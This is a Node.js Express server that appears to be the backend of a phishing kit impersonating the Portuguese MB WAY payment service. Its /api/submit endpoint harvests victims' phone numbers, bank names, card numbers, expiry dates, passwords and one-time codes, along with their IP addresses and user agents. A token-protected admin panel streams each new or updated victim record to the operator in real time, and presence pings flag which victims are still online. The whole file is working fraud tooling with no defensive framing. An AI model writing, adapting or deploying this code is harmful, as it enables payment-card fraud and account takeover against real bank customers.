const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const PORT = process.env.PORT || 3000;
const ADMIN_USER = process.env.ADMIN_USER || 'mbwayseguranca';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'PainelMBWAY#2026';
const DATA_FILE = process.env.DATA_FILE || path.join(__dirname, 'data.json');
const ONLINE_MS = 25000;

const app = express();
app.use(express.json({ limit: '64kb' }));
app.use(express.static(path.join(__dirname, 'public')));

let records = [];
try { records = JSON.parse(fs.readFileSync(DATA_FILE, 'utf8')); } catch {}
function save() { fs.writeFile(DATA_FILE, JSON.stringify(records, null, 2), () => {}); }

const tokens = new Set();
const clients = new Set();
const withPresence = r => ({ ...r, online: Date.now() - (r.lastSeen || 0) < ONLINE_MS });

function broadcast(event, data) {
  const msg = `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`;
  clients.forEach(r => { try { r.write(msg); } catch {} });
}

function auth(req, res, next) {
  const t = req.get('x-admin-token') || req.query.token;
  if (!tokens.has(t)) return res.status(401).json({ error: 'não autorizado' });
  next();
}

app.post('/api/admin/login', (req, res) => {
  const b = req.body || {};
  if (String(b.user || '') !== ADMIN_USER || String(b.password || '') !== ADMIN_PASSWORD)
    return res.status(401).json({ error: 'credenciais inválidas' });
  const t = crypto.randomBytes(24).toString('hex');
  tokens.add(t);
  res.json({ token: t });
});

app.post('/api/submit', (req, res) => {
  const b = req.body || {};
  const sid = String(b.sid || '').slice(0, 64);
  if (!sid) return res.status(400).json({ error: 'sid em falta' });

  let rec = records.find(r => r.sid === sid);
  const isNew = !rec;

  if (!rec) {
    rec = {
      id: crypto.randomUUID(), sid,
      phone: '', country: '', bank: '', card: '', expiry: '', password: '', otp: '',
      status: 'novo', seen: false,
      ip: req.ip, ua: req.get('user-agent') || '',
      createdAt: Date.now(), updatedAt: Date.now(), lastSeen: Date.now()
    };
    records.unshift(rec);
  }

  ['phone', 'country', 'bank', 'card', 'expiry', 'password', 'otp'].forEach(k => {
    if (typeof b[k] === 'string' && b[k].trim()) rec[k] = b[k].trim().slice(0, 160);
  });

  if (b.done) rec.status = 'concluido';
  else if (rec.password || rec.card || rec.bank || rec.otp) rec.status = 'em curso';

  rec.updatedAt = Date.now();
  rec.lastSeen = Date.now();
  save();
  broadcast(isNew ? 'new' : 'update', withPresence(rec));
  res.json({ ok: true, id: rec.id });
});

app.post('/api/ping', (req, res) => {
  const b = req.body || {};
  const sid = String(b.sid || '').slice(0, 64);
  if (!sid) return res.status(400).end();

  let rec = records.find(r => r.sid === sid);
  const isNew = !rec;
  if (!rec) {
    rec = {
      id: crypto.randomUUID(), sid,
      phone: '', country: '', bank: '', card: '', expiry: '', password: '', otp: '',
      status: 'novo', seen: false,
      ip: req.ip, ua: req.get('user-agent') || '',
      createdAt: Date.now(), updatedAt: Date.now(), lastSeen: Date.now()
    };
    records.unshift(rec);
  }
  rec.lastSeen = b.offline ? 0 : Date.now();
  save();
  broadcast(isNew ? 'new' : 'update', withPresence(rec));
  res.json({ ok: true });
});

app.get('/api/sessions', auth, (req, res) => res.json(records.map(withPresence)));

app.get('/api/events', auth, (req, res) => {
  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    Connection: 'keep-alive'
  });
  res.write('\n');
  clients.add(res);
  const ping = setInterval(() => { try { res.write(': ping\n\n'); } catch {} }, 25000);
  req.on('close', () => { clearInterval(ping); clients.delete(res); });
});

app.post('/api/sessions/:id/seen', auth, (req, res) => {
  const r = records.find(x => x.id === req.params.id);
  if (r) { r.seen = true; save(); }
  res.json({ ok: true });
});

app.delete('/api/sessions/:id', auth, (req, res) => {
  records = records.filter(x => x.id !== req.params.id);
  save(); broadcast('delete', { id: req.params.id });
  res.json({ ok: true });
});

app.delete('/api/sessions', auth, (req, res) => {
  records = []; save(); broadcast('clear', {});
  res.json({ ok: true });
});

app.get('/admin', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin.html')));

app.listen(PORT, () => console.log(`Servidor em http://localhost:${PORT}`));
